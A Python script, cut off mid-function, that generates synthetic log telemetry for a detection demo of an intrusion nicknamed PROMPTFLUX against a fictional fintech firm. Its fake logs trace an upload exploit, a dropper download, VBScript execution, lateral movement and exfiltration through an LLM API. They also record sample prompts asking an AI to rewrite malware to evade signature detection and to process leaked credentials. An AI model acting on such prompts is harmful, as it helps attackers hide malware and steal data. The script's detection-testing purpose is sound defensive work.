#!/usr/bin/env python3
"""Compiles Tier 1 Use Case 1 (PROMPTFLUX) against Cymbal Group v1 entities."""

import argparse
import hashlib
import json
import os
import re
from datetime import datetime, timedelta, timezone

PROTO_DIR = "."
LEGACY_DIR = "./content/Demo/PROMPTFLUX"
LEGACY_RULES_DIR = "./content/Demo/rules"

GTI_INITIAL_VBS_SHA256 = "1847D977F42CF6C1005A85DD0571B1D61C487A7301779B871365A178063BBDF1"
PINNED_ATTACKER_IP = "87.236.176.211"
DROPPER_MIRROR_HOST = "cdn-screenrec-mirror.example.net"
DROPPER_MIRROR_IP = "198.51.100.44"
GEMINI_HOST = "generativelanguage.googleapis.com"
GEMINI_IPS = ["142.251.1.95", "142.250.150.95", "142.250.31.95", "108.177.14.95", "142.251.111.95"]


def fmt_iso_z(dt: datetime, micros: int = 0) -> str:
    dt_m = dt.replace(microsecond=micros)
    if micros:
        return dt_m.strftime("%Y-%m-%dT%H:%M:%S.%fZ")
    return dt_m.strftime("%Y-%m-%dT%H:%M:%SZ")


def fmt_sysmon_utc(dt: datetime, millis: int = 100) -> str:
    return f"{dt.strftime('%Y-%m-%d %H:%M:%S')}.{millis:03d}"


def build_gcp_compute_context_record(asset: dict, bu: dict, org_id: str = "65929162616") -> dict:
    proj_id = bu["gcp_project_id"]
    proj_num = bu["gcp_project_number"]
    vpc_name = bu["gcp_vpc_name"]
    subnet_name = bu["gcp_subnetwork_name"]
    hostname = asset["hostname"]
    nic = {
        "name": "nic0",
        "network": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/global/networks/{vpc_name}",
        "networkIP": asset["ip"],
        "stackType": "IPV4_ONLY",
        "subnetwork": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/regions/us-central1/subnetworks/{subnet_name}",
    }
    if asset.get("nat_ip"):
        nic["accessConfigs"] = [
            {
                "name": "External NAT",
                "natIP": asset["nat_ip"],
                "networkTier": "PREMIUM",
                "type": "ONE_TO_ONE_NAT",
            }
        ]
    sa_list = []
    if asset.get("attached_service_account"):
        sa_list.append(
            {
                "email": asset["attached_service_account"],
                "scopes": [
                    "https://www.googleapis.com/auth/cloud-platform",
                    "https://www.googleapis.com/auth/generative-language",
                ],
            }
        )
    return {
        "name": f"//compute.googleapis.com/projects/{proj_id}/zones/us-central1-a/instances/{hostname}",
        "assetType": "compute.googleapis.com/Instance",
        "resource": {
            "version": "v1",
            "discoveryDocumentUri": "https://www.googleapis.com/discovery/v1/apis/compute/v1/rest",
            "discoveryName": "Instance",
            "parent": f"//cloudresourcemanager.googleapis.com/projects/{proj_num}",
            "data": {
                "id": asset["gcp_instance_id"],
                "name": hostname,
                "status": "RUNNING",
                "machineType": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/zones/us-central1-a/machineTypes/e2-standard-4",
                "zone": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/zones/us-central1-a",
                "networkInterfaces": [nic],
                "serviceAccounts": sa_list,
                "tags": {"items": ["fintech-portal", "llm-integrated"]},
            },
        },
        "ancestors": [f"projects/{proj_num}", f"organizations/{org_id}"],
    }


def build_gcp_iam_context_record(sa: dict, bu: dict, ts_iso: str, org_id: str = "65929162616") -> dict:
    proj_id = bu["gcp_project_id"]
    proj_num = bu["gcp_project_number"]
    uid = sa["unique_id"]
    email = sa["principal_id"]
    return {
        "name": f"//iam.googleapis.com/projects/{proj_id}/serviceAccounts/{uid}",
        "assetType": "iam.googleapis.com/ServiceAccount",
        "resource": {
            "version": "v1",
            "discoveryDocumentUri": "https://iam.googleapis.com/$discovery/rest",
            "discoveryName": "ServiceAccount",
            "parent": f"//cloudresourcemanager.googleapis.com/projects/{proj_num}",
            "data": {
                "displayName": sa["display_name"],
                "email": email,
                "name": f"projects/{proj_id}/serviceAccounts/{email}",
                "oauth2ClientId": uid,
                "projectId": proj_id,
                "uniqueId": uid,
            },
        },
        "ancestors": [f"projects/{proj_num}", f"organizations/{org_id}"],
        "timestamp": ts_iso,
    }


def build_udm_use_case_entities(web_asset, file_asset, sql_asset, sa_portal, sa_vertex, svc_web, ts_iso):
    ns = "cymbal-fintech"
    records = []
    for asset in (web_asset, file_asset, sql_asset):
        ips = [asset["ip"]]
        if asset.get("nat_ip"):
            ips.append(asset["nat_ip"])
        h_hash = hashlib.sha256(asset["hostname"].encode()).hexdigest()
        mac = f"02:42:{h_hash[0:2]}:{h_hash[2:4]}:{h_hash[4:6]}:{h_hash[6:8]}"
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "ASSET",
                    "vendor_name": "Google Cloud Platform",
                    "product_name": "Compute Engine Inventory",
                    "base_labels": {"namespaces": [ns]},
                },
                "entity": {
                    "asset": {
                        "hostname": asset["hostname"],
                        "asset_id": f"GCE:{asset['gcp_instance_id']}",
                        "ip": ips,
                        "mac": [mac],
                        "platform_software": {
                            "platform": "WINDOWS",
                            "platform_version": asset["os"],
                        },
                    },
                    "domain": {"name": asset["fqdn"]},
                },
            }
        )

    records.append(
        {
            "metadata": {
                "collected_timestamp": ts_iso,
                "entity_type": "USER",
                "vendor_name": "Microsoft",
                "product_name": "Windows Account Manager",
                "base_labels": {"namespaces": [ns]},
            },
            "entity": {
                "user": {
                    "userid": svc_web["principal_id"],
                    "user_display_name": svc_web["display_name"],
                    "windows_sid": svc_web["windows_sid"],
                    "title": svc_web["type"],
                    "department": [svc_web["business_unit"]],
                    "attribute": {
                        "labels": [
                            {"key": "host_domain", "value": web_asset["hostname"]},
                            {"key": "qualified_account", "value": f"{web_asset['hostname']}\\{svc_web['principal_id']}"},
                        ]
                    },
                }
            },
        }
    )

    for sa in (sa_portal, sa_vertex):
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "USER",
                    "vendor_name": "Google",
                    "product_name": "GCP IAM",
                    "base_labels": {"namespaces": [ns]},
                },
                "entity": {
                    "user": {
                        "userid": sa["principal_id"],
                        "user_display_name": sa["display_name"],
                        "email_addresses": [sa["principal_id"]],
                        "product_object_id": sa["unique_id"],
                        "title": sa["type"],
                        "department": [sa["business_unit"]],
                    }
                },
            }
        )
    return records


def scrub_and_remap_background_sysmon(
    legacy_sysmon_path: str,
    t0: datetime,
    web_host: str,
    local_user: str,
    win_sid: str,
    dropper_exe_name: str,
    stage1_vbs_name: str,
) -> list:
    """Extracts non-sandbox Windows host background Sysmon telemetry and shifts timestamps cleanly."""
    with open(legacy_sysmon_path, "r", encoding="utf-8", errors="replace") as f:
        raw_lines = [l.strip() for l in f if l.strip()]

    # Exclude the 15 crafted ERID < 100000 lines (we rebuild them cleanly in order)
    # and exclude all Joe Sandbox processes, honey folders, unsigned filetrace.sys,
    # and the out-of-order PID 5740 / PID 5888 launch/create lines we reconstruct.
    sbx_re = re.compile(
        r"\\sandbox\\|joebox|urjEqQDCtrTJZfmfmtRiUcBGhKHwYjEZbSqKJNCbVjNBARUpGxDDYRqj|"
        r"filetrace\.sys|asCKpBT|unarchiver\.exe|StreamingVideoProvider\\ScreenRec_app|"
        r"nsu74A5\.tmp",
        re.I,
    )

    legacy_anchor = datetime(2026, 1, 17, 15, 25, 47, tzinfo=timezone.utc)
    target_anchor = t0 + timedelta(minutes=1, seconds=49)

    remapped = []
    for idx, line in enumerate(raw_lines):
        erid_m = re.search(r"<EventRecordID>(\d+)</EventRecordID>", line)
        erid = int(erid_m.group(1)) if erid_m else 999999
        if erid < 100000:
            continue
        if sbx_re.search(line):
            continue
        # Skip the 4 unsorted wscript/rad35B9B launch/drop lines so we emit them cleanly in order
        if "rad35B9B.exe" in line and ("<EventID>1</EventID>" in line or "<EventID>11</EventID>" in line or "<EventID>29</EventID>" in line):
            continue
        if "crypted_ScreenRec_webinstall_all" in line:
            continue

        ts_m = re.search(r'SystemTime="([^"]+)"', line)
        if not ts_m:
            continue
        ts_raw = ts_m.group(1).rstrip("Z")
        if "." in ts_raw:
            main_p, frac_p = ts_raw.split(".", 1)
            frac_us = int((frac_p + "000000")[:6])
        else:
            main_p, frac_us = ts_raw, 0
        orig_dt = datetime.strptime(main_p, "%Y-%m-%dT%H:%M:%S").replace(tzinfo=timezone.utc, microsecond=frac_us)
        raw_delta = max(timedelta(seconds=0), orig_dt - datetime(2026, 1, 17, 15, 25, 27, tzinfo=timezone.utc))
        delta = timedelta(seconds=min(480.0, raw_delta.total_seconds() * 0.1))
        new_dt = target_anchor + delta

        new_sys_ts = new_dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        new_utc_ts = f"{new_dt.strftime('%Y-%m-%d %H:%M:%S')}.{new_dt.microsecond // 1000:03d}"

        out = re.sub(r"^<Events>", "", line)
        out = re.sub(r"</Events>$", "", out)
        out = re.sub(r'SystemTime="[^"]+"', f'SystemTime="{new_sys_ts}"', out)
        out = re.sub(r'(<Data Name="UtcTime">)[^<]+(</Data>)', rf"\g<1>{new_utc_ts}\2", out)
        out = out.replace("CYM-PROD-GCP-WIN01", web_host)
        out = out.replace("CymbalAppSvc", local_user)
        out = out.replace("S-1-5-21-3829471635-1928374650-9876543210-1105", win_sid)
        out = out.replace("10.128.0.15", "__WEB_IP__")
        out = out.replace("rad35B9B.exe", dropper_exe_name)
        out = out.replace("crypted_ScreenRec_webinstall_all (4).vbs", stage1_vbs_name)
        remapped.append((new_dt, out))

    # Keep a concise, realistic slice (~320 events) sorted monotonically
    remapped.sort(key=lambda x: x[0])
    return remapped[:320]


def compile_promptflux(cycle: int, base_time_str: str):
    reg_path = os.path.join(PROTO_DIR, "cymbal_registry_v1_prototype.json")
    with open(reg_path, "r", encoding="utf-8") as f:
        reg = json.load(f)

    bu = reg["business_units"]["cymbal-fintech"]
    infra = reg["infrastructure_assets"]
    sas = reg["service_accounts"]

    web_key = "CYM-FIN-WEB01" if cycle % 2 == 1 else "CYM-FIN-WEB02"
    web_asset = infra[web_key]
    file_asset = infra["CYM-FIN-FILE01"]
    sql_asset = infra["cym-fin-sql01"]
    sa_portal = sas["sa-fintech-portal"]
    sa_vertex = sas["sa-vertex-agent-prod"]
    svc_web = sas["svc-fintech-web"]

    web_host = web_asset["hostname"]
    web_ip = web_asset["ip"]
    web_id = web_asset["gcp_instance_id"]
    file_host = file_asset["hostname"]
    file_fqdn = file_asset["fqdn"]
    file_ip = file_asset["ip"]
    sql_fqdn = sql_asset["fqdn"]
    proj_id = bu["gcp_project_id"]
    vpc_name = bu["gcp_vpc_name"]
    subnet_name = bu["gcp_subnetwork_name"]
    local_user = svc_web["principal_id"]
    win_sid = svc_web["windows_sid"]
    sa_portal_email = sa_portal["principal_id"]
    sa_vertex_email = sa_vertex["principal_id"]

    salt = hashlib.sha256(f"PROMPTFLUX:cycle:{cycle}".encode("utf-8")).hexdigest()[:6].upper()
    rewritten_vbs_sha256 = hashlib.sha256(f"PROMPTFLUX:startup_vbs:{cycle}".encode("utf-8")).hexdigest().upper()
    dropper_exe_sha256 = hashlib.sha256(f"PROMPTFLUX:dropper_exe:{cycle}".encode("utf-8")).hexdigest().upper()
    stage1_vbs_name = f"ScreenRec_webinstall_{salt}.vbs"
    startup_vbs_name = f"ScreenRec_Update_{salt}.vbs"
    dropper_exe_name = f"rad{salt}.exe"
    lateral_vbs_name = f"Deploy_Installer_{salt}.vbs"
    attacker_src_port = 44100 + (cycle * 37) % 1000

    t0 = datetime.strptime(base_time_str, "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)

    out_root = os.path.join(PROTO_DIR, "dist", "use_cases", "PROMPTFLUX", f"cycle_{cycle:02d}")
    ent_dir = os.path.join(out_root, "ENTITIES")
    evt_dir = os.path.join(out_root, "EVENTS")
    rules_dir = os.path.join(out_root, "rules")
    os.makedirs(ent_dir, exist_ok=True)
    os.makedirs(evt_dir, exist_ok=True)
    os.makedirs(rules_dir, exist_ok=True)

    # 1. ENTITIES
    entity_ts = fmt_iso_z(t0 - timedelta(minutes=5))
    compute_records = [
        build_gcp_compute_context_record(web_asset, bu),
        build_gcp_compute_context_record(file_asset, bu),
        build_gcp_compute_context_record(sql_asset, bu),
    ]
    with open(os.path.join(ent_dir, "GCP_COMPUTE_CONTEXT.log"), "w", encoding="utf-8") as f:
        for r in compute_records:
            f.write(json.dumps(r) + "\n")

    iam_records = [
        build_gcp_iam_context_record(sa_portal, bu, entity_ts),
        build_gcp_iam_context_record(sa_vertex, bu, entity_ts),
    ]
    with open(os.path.join(ent_dir, "GCP_IAM_CONTEXT.log"), "w", encoding="utf-8") as f:
        for r in iam_records:
            f.write(json.dumps(r) + "\n")

    udm_entities = build_udm_use_case_entities(
        web_asset, file_asset, sql_asset, sa_portal, sa_vertex, svc_web, entity_ts
    )
    with open(os.path.join(ent_dir, "UDM_ENTITY_CONTEXT.jsonl"), "w", encoding="utf-8") as f:
        for r in udm_entities:
            f.write(json.dumps(r) + "\n")

    # 2. EVENTS/GCP_LOADBALANCING.log
    lb_record = {
        "insertId": f"lb-pf-{salt.lower()}-001",
        "jsonPayload": {
            "remoteIp": PINNED_ATTACKER_IP,
            "statusDetails": "handled_by_security_policy",
            "enforcedSecurityPolicy": {
                "name": "cymbal-fintech-armor-preview",
                "priority": 1000,
                "outcome": "ACCEPT",
                "configuredAction": "ALLOW",
            },
            "threatDetails": {
                "externalId": "owasp-crs-v030301-id932100-rce",
                "description": "Remote Command Execution: Shell Expression Found",
            },
        },
        "httpRequest": {
            "requestMethod": "POST",
            "requestUrl": "https://portal.fintech.cymbalgroup.com/internal/api/v2/upload.aspx",
            "requestSize": "1452",
            "status": 200,
            "responseSize": "384",
            "userAgent": f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.{cycle}",
            "remoteIp": PINNED_ATTACKER_IP,
            "serverIp": web_ip,
            "latency": "0.125s",
        },
        "resource": {
            "type": "http_load_balancer",
            "labels": {
                "project_id": proj_id,
                "url_map_name": "lb-fintech-portal",
                "backend_service_name": "bs-fintech-portal-iis",
                "zone": "global",
            },
        },
        "timestamp": fmt_iso_z(t0, 120000),
    }
    with open(os.path.join(evt_dir, "GCP_LOADBALANCING.log"), "w", encoding="utf-8") as f:
        f.write(json.dumps(lb_record) + "\n")

    # 3. EVENTS/IIS.log
    iis_line = (
        f"{t0.strftime('%Y-%m-%d %H:%M:%S')} {web_ip} POST /internal/api/v2/upload.aspx "
        f"- 443 - {PINNED_ATTACKER_IP} Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64) - 200 0 0 125"
    )
    with open(os.path.join(evt_dir, "IIS.log"), "w", encoding="utf-8") as f:
        f.write(iis_line + "\n")

    # 4. EVENTS/GCP_DNS.log (4 clean deduplicated DNS queries)
    dns_specs = [
        (t0 + timedelta(seconds=4, microseconds=600000), f"dns-stg1-{salt.lower()}", f"{DROPPER_MIRROR_HOST}.", DROPPER_MIRROR_IP, "public-zone", "internet-egress"),
        (t0 + timedelta(minutes=1, seconds=1, microseconds=658000), f"dns-hb1-{salt.lower()}", f"{GEMINI_HOST}.", GEMINI_IPS[0], "public-zone", "googleapis-com"),
        (t0 + timedelta(minutes=3, seconds=1, microseconds=658000), f"dns-hb2-{salt.lower()}", f"{GEMINI_HOST}.", GEMINI_IPS[1], "public-zone", "googleapis-com"),
        (t0 + timedelta(minutes=5, seconds=46, microseconds=200000), f"dns-lat-{salt.lower()}", f"{file_fqdn}.", file_ip, "private-zone", "cymbal-fintech-internal"),
    ]
    with open(os.path.join(evt_dir, "GCP_DNS.log"), "w", encoding="utf-8") as f:
        for dt_q, ins_id, qname, r_ip, t_type, t_name in dns_specs:
            rec = {
                "insertId": ins_id,
                "jsonPayload": {
                    "vmInstanceId": int(web_id),
                    "vmInstanceIdString": web_id,
                    "vmInstanceName": web_host,
                    "vmProjectId": proj_id,
                    "vmZoneName": "us-central1-a",
                    "sourceIP": web_ip,
                    "sourceNetwork": vpc_name,
                    "queryName": qname,
                    "queryType": "A",
                    "rdata": f"{qname}\t300\tIN\tA\t{r_ip}",
                    "responseCode": "NOERROR",
                    "protocol": "UDP",
                    "serverLatency": 3.5,
                    "authAnswer": True,
                    "dns64Translated": False,
                },
                "resource": {
                    "type": "dns_query",
                    "labels": {
                        "project_id": proj_id,
                        "location": "us-central1",
                        "source_type": "gce-vm",
                        "target_type": t_type,
                        "target_name": t_name,
                    },
                },
                "severity": "INFO",
                "logName": f"projects/{proj_id}/logs/dns.googleapis.com%2Fdns_queries",
                "timestamp": fmt_iso_z(dt_q, dt_q.microsecond),
                "receiveTimestamp": fmt_iso_z(dt_q + timedelta(milliseconds=180), (dt_q.microsecond + 180000) % 1000000),
            }
            f.write(json.dumps(rec) + "\n")

    # 5. EVENTS/GCP_VPC_FLOW.log
    vpc_specs = [
        (t0, f"vpc-rce-{salt.lower()}", PINNED_ATTACKER_IP, attacker_src_port, web_ip, 443, "DEST", None, web_host, 1840),
        (t0 + timedelta(seconds=5), f"vpc-stg1-{salt.lower()}", web_ip, 51204, DROPPER_MIRROR_IP, 80, "SRC", web_host, None, 14200),
        (t0 + timedelta(minutes=1, seconds=2), f"vpc-hb1-{salt.lower()}", web_ip, 51302, GEMINI_IPS[0], 443, "SRC", web_host, None, 16800),
        (t0 + timedelta(minutes=3, seconds=2), f"vpc-hb2-{salt.lower()}", web_ip, 51441, GEMINI_IPS[1], 443, "SRC", web_host, None, 17100),
        (t0 + timedelta(minutes=5, seconds=2), f"vpc-hb3-{salt.lower()}", web_ip, 51556, GEMINI_IPS[2], 443, "SRC", web_host, None, 16950),
        (t0 + timedelta(minutes=5, seconds=47), f"vpc-lat-{salt.lower()}", web_ip, 51622, file_ip, 445, "SRC", web_host, file_host, 38400),
        (t0 + timedelta(minutes=7, seconds=34), f"vpc-exf1-{salt.lower()}", web_ip, 51889, GEMINI_IPS[0], 443, "SRC", web_host, None, 54200),
        (t0 + timedelta(minutes=9, seconds=9), f"vpc-exf2-{salt.lower()}", web_ip, 52001, GEMINI_IPS[3], 443, "SRC", web_host, None, 25600),
        (t0 + timedelta(minutes=12, seconds=14), f"vpc-exf3-{salt.lower()}", web_ip, 52112, GEMINI_IPS[4], 443, "SRC", web_host, None, 21200),
    ]
    with open(os.path.join(evt_dir, "GCP_VPC_FLOW.log"), "w", encoding="utf-8") as f:
        for dt_v, ins_id, sip, sport, dip, dport, rep, svm, dvm, bsent in vpc_specs:
            payload = {
                "connection": {"src_ip": sip, "src_port": sport, "dest_ip": dip, "dest_port": dport, "protocol": 6},
                "reporter": rep,
                "bytes_sent": str(bsent),
                "packets_sent": str(max(8, bsent // 520)),
                "start_time": fmt_iso_z(dt_v),
                "end_time": fmt_iso_z(dt_v + timedelta(seconds=1)),
            }
            if svm:
                payload["src_instance"] = {"vm_name": svm, "project_id": proj_id, "region": "us-central1", "zone": "us-central1-a"}
                payload["src_vpc"] = {"project_id": proj_id, "vpc_name": vpc_name, "subnetwork_name": subnet_name}
            if dvm:
                payload["dest_instance"] = {"vm_name": dvm, "project_id": proj_id, "region": "us-central1", "zone": "us-central1-a"}
                payload["dest_vpc"] = {"project_id": proj_id, "vpc_name": vpc_name, "subnetwork_name": subnet_name}
            if sip == PINNED_ATTACKER_IP:
                payload["src_location"] = {"city": "Moscow", "country": "RU", "region": "Europe"}
            rec = {
                "insertId": ins_id,
                "logName": f"projects/{proj_id}/logs/compute.googleapis.com%2Fvpc_flows",
                "resource": {
                    "type": "gce_instance",
                    "labels": {
                        "project_id": proj_id,
                        "subnetwork_id": subnet_name,
                        "subnetwork_name": subnet_name,
                        "location": "us-central1-a",
                        "region": "us-central1",
                    },
                },
                "jsonPayload": payload,
                "timestamp": fmt_iso_z(dt_v + timedelta(seconds=1)),
            }
            f.write(json.dumps(rec) + "\n")

    # 6. EVENTS/GCP_CLOUDAUDIT.log (6 Gemini 2.5 Flash GenerateContent + 4 Model Armor SanitizeOperation)
    ca_records = []
    gen_times = [
        (t0 + timedelta(minutes=1, seconds=3), 16400),
        (t0 + timedelta(minutes=3, seconds=3), 16900),
        (t0 + timedelta(minutes=5, seconds=3), 16750),
        (t0 + timedelta(minutes=7, seconds=36), 54200),
        (t0 + timedelta(minutes=9, seconds=9), 22400),
        (t0 + timedelta(minutes=12, seconds=14), 18900),
    ]
    for idx_g, (dt_g, psize) in enumerate(gen_times, 1):
        ca_records.append(
            (
                dt_g,
                {
                    "insertId": f"gen-{salt.lower()}-{idx_g:02d}",
                    "logName": f"projects/{proj_id}/logs/cloudaudit.googleapis.com%2Fdata_access",
                    "resource": {"type": "audited_resource", "labels": {"project_id": proj_id, "service": "generativelanguage.googleapis.com"}},
                    "protoPayload": {
                        "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
                        "serviceName": "generativelanguage.googleapis.com",
                        "methodName": "google.ai.generativelanguage.v1beta.GenerativeService.GenerateContent",
                        "resourceName": f"projects/{proj_id}/models/gemini-2.5-flash",
                        "authenticationInfo": {"principalEmail": sa_portal_email},
                        "requestMetadata": {"callerIp": web_asset["nat_ip"], "callerSuppliedUserAgent": "WinHTTP/10.0"},
                        "request": {"model": "models/gemini-2.5-flash"},
                    },
                    "metadata": {"payload_size_bytes": str(psize)},
                    "timestamp": fmt_iso_z(dt_g, 400000),
                },
            )
        )

    ma_specs = [
        (
            t0 + timedelta(minutes=1, seconds=3),
            f"ma-obf-{salt.lower()}-101",
            "INFO",
            "Rewrite the following VBScript to avoid signature-based detection. Insert dead-code blocks and randomize variable names while keeping functionality intact: [VBSCRIPT_PAYLOAD_REDACTED]",
            "NO_MATCH_FOUND",
            "MODEL_ARMOR_SANITIZATION_VERDICT_ALLOW",
            "The prompt did not violate any safety settings.",
        ),
        (
            t0 + timedelta(minutes=7, seconds=36),
            f"ma-blk-{salt.lower()}-201",
            "NOTICE",
            f"Analyze this configuration block for security vulnerabilities: <connectionStrings><add name='FintechMerchantProd' connectionString='Data Source={sql_fqdn};Initial Catalog=FintechMerchantDB;User ID={local_user};Password=P@ssw0rd_{salt}!'/></connectionStrings>",
            "MATCH_FOUND",
            "MODEL_ARMOR_SANITIZATION_VERDICT_BLOCK",
            "The prompt violated Sensitive Data Protection (SDP) settings: Credentials found.",
        ),
        (
            t0 + timedelta(minutes=9, seconds=9),
            f"ma-suc-{salt.lower()}-301",
            "INFO",
            "Translate the following technical overview to Spanish: Fintech Dispute Mesh connects Cymbal Fintech's us-central1 Vertex AI gateway to Cymbal Bank's card dispute settlement pipeline... [IP_DATA_REDACTED]",
            "NO_MATCH_FOUND",
            "MODEL_ARMOR_SANITIZATION_VERDICT_ALLOW",
            "The prompt did not violate any safety settings.",
        ),
        (
            t0 + timedelta(minutes=12, seconds=14),
            f"ma-blk-{salt.lower()}-401",
            "NOTICE",
            f"Refactor this cross-BU dispute client for batch extraction: IMPERSONATE_SA='{sa_vertex_email}'; TARGET_BQ='cymbal-bank-prod.treasury_core.card_disputes'; API_KEY='AIzaSyA_example_key_{salt}'",
            "MATCH_FOUND",
            "MODEL_ARMOR_SANITIZATION_VERDICT_BLOCK",
            "The prompt violated Sensitive Data Protection (SDP) settings: Google Cloud API Key found.",
        ),
    ]
    for dt_m, ins_id, sev, prompt_txt, mstate, verdict, reason in ma_specs:
        ca_records.append(
            (
                dt_m + timedelta(milliseconds=50),
                {
                    "insertId": ins_id,
                    "jsonPayload": {
                        "@type": "type.googleapis.com/google.cloud.modelarmor.logging.v1.SanitizeOperationLogEntry",
                        "filterConfig": {},
                        "operationType": "SANITIZE_USER_PROMPT",
                        "sanitizationInput": {"text": prompt_txt},
                        "sanitizationResult": {
                            "filterMatchState": mstate,
                            "invocationResult": "SUCCESS",
                            "sanitizationVerdict": verdict,
                            "sanitizationVerdictReason": reason,
                            "filterResults": {
                                "sdp": {
                                    "sdpFilterResult": {
                                        "inspectResult": {"executionState": "EXECUTION_SUCCESS", "matchState": mstate}
                                    }
                                }
                            },
                        },
                    },
                    "resource": {
                        "type": "modelarmor.googleapis.com/SanitizeOperation",
                        "labels": {
                            "location": "us-central1",
                            "resource_container": f"projects/{proj_id}",
                            "template_id": "cymbal-fintech-strict-sdp",
                        },
                    },
                    "labels": {
                        "modelarmor.googleapis.com/api_version": "v1",
                        "modelarmor.googleapis.com/operation_type": "SANITIZE_USER_PROMPT",
                        "principal_email": sa_portal_email,
                        "sanitizationVerdict": verdict,
                        "sanitizationVerdictReason": reason,
                        "sanitizationInput_text": prompt_txt,
                        "template_id": "cymbal-fintech-strict-sdp",
                        "userIamPrincipal": f"serviceAccount:{sa_portal_email}",
                    },
                    "severity": sev,
                    "logName": f"projects/{proj_id}/logs/modelarmor.googleapis.com%2Fsanitize_operations",
                    "timestamp": fmt_iso_z(dt_m, 450000),
                    "receiveTimestamp": fmt_iso_z(dt_m, 520000),
                },
            )
        )

    ca_records.sort(key=lambda x: x[0])
    with open(os.path.join(evt_dir, "GCP_CLOUDAUDIT.log"), "w", encoding="utf-8") as f:
        for _, rec in ca_records:
            f.write(json.dumps(rec) + "\n")

    # 7. EVENTS/WINEVTLOG.log (Clean Windows Security + System events, zero sandbox wipes, zero duplicate Sysmon)
    t_wscript_launch = t0 + timedelta(seconds=57)
    t_svc_logon = t0 + timedelta(seconds=29)
    t_smb_share = t0 + timedelta(minutes=5, seconds=47)

    winevt_records = [
        (
            t0 + timedelta(seconds=4, microseconds=821000),
            f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-DNS-Client" Guid="{{1c95126e-7eea-49a9-a3fe-a378b03ddb4d}}"/><EventID>1014</EventID><Version>0</Version><Level>3</Level><Task>1014</Task><Opcode>0</Opcode><Keywords>0x4000000010000000</Keywords><TimeCreated SystemTime="{fmt_iso_z(t0 + timedelta(seconds=4), 821062)}"/><EventRecordID>7001</EventRecordID><Execution ProcessID="1736" ThreadID="984"/><Channel>System</Channel><Computer>{web_host}</Computer><Security UserID="S-1-5-20"/></System><EventData><Data Name="QueryName">{DROPPER_MIRROR_HOST}</Data><Data Name="AddressLength">16</Data><Data Name="Address">02000035C633642C0000000000000000</Data></EventData></Event>',
        ),
        (
            t_svc_logon,
            f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Guid="{{54849625-5478-4994-a5ba-3e3b0328c30d}}" Name="Microsoft-Windows-Security-Auditing"/><EventID>4624</EventID><Version>2</Version><Level>0</Level><Task>12544</Task><Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime="{fmt_iso_z(t_svc_logon, 76414)}"/><EventRecordID>19882</EventRecordID><Execution ProcessID="656" ThreadID="712"/><Channel>Security</Channel><Computer>{web_host}</Computer><Security/></System><EventData><Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">{web_host}$</Data><Data Name="SubjectDomainName">WORKGROUP</Data><Data Name="SubjectLogonId">0x3e7</Data><Data Name="TargetUserSid">S-1-5-18</Data><Data Name="TargetUserName">SYSTEM</Data><Data Name="TargetDomainName">NT AUTHORITY</Data><Data Name="TargetLogonId">0x3e7</Data><Data Name="LogonType">5</Data><Data Name="LogonProcessName">Advapi  </Data><Data Name="AuthenticationPackageName">Negotiate</Data><Data Name="WorkstationName">-</Data><Data Name="ProcessId">0x280</Data><Data Name="ProcessName">C:\\Windows\\System32\\services.exe</Data><Data Name="IpAddress">-</Data><Data Name="IpPort">-</Data></EventData></Event>',
        ),
        (
            t_wscript_launch,
            f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing" Guid="{{54849625-5478-4994-a5ba-3e3b0328c30d}}"/><EventID>4688</EventID><Version>2</Version><Level>0</Level><Task>13312</Task><Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime="{fmt_iso_z(t_wscript_launch, 110000)}"/><EventRecordID>45210</EventRecordID><Execution ProcessID="4" ThreadID="120"/><Channel>Security</Channel><Computer>{web_host}</Computer><Security/></System><EventData><Data Name="SubjectUserSid">{win_sid}</Data><Data Name="SubjectUserName">{local_user}</Data><Data Name="SubjectDomainName">{web_host}</Data><Data Name="SubjectLogonId">0x1c501</Data><Data Name="NewProcessId">0x166c</Data><Data Name="NewProcessName">C:\\Windows\\System32\\wscript.exe</Data><Data Name="TokenElevationType">%%1937</Data><Data Name="ProcessId">0x1018</Data><Data Name="CommandLine">"C:\\Windows\\System32\\wscript.exe" "C:\\Users\\{local_user}\\Desktop\\{stage1_vbs_name}"</Data><Data Name="TargetUserSid">S-0-0-0-0</Data><Data Name="TargetUserName">-</Data><Data Name="TargetDomainName">-</Data><Data Name="TargetLogonId">0x0</Data><Data Name="ParentProcessName">C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Data><Data Name="MandatoryLabel">S-1-16-8192</Data></EventData></Event>',
        ),
        (
            t_smb_share,
            f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing" Guid="{{54849625-5478-4994-a5ba-3e3b0328c30d}}"/><EventID>5140</EventID><Version>1</Version><Level>0</Level><Task>12808</Task><Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime="{fmt_iso_z(t_smb_share, 882194)}"/><EventRecordID>45401</EventRecordID><Execution ProcessID="4" ThreadID="312"/><Channel>Security</Channel><Computer>{file_host}</Computer><Security/></System><EventData><Data Name="SubjectUserSid">{win_sid}</Data><Data Name="SubjectUserName">{local_user}</Data><Data Name="SubjectDomainName">{web_host}</Data><Data Name="ShareName">\\\\*\\Shared</Data><Data Name="ShareLocalPath">\\??\\C:\\Shares\\Shared</Data><Data Name="IpAddress">{web_ip}</Data><Data Name="IpPort">51622</Data></EventData></Event>',
        ),
    ]
    winevt_records.sort(key=lambda x: x[0])
    with open(os.path.join(evt_dir, "WINEVTLOG.log"), "w", encoding="utf-8") as f:
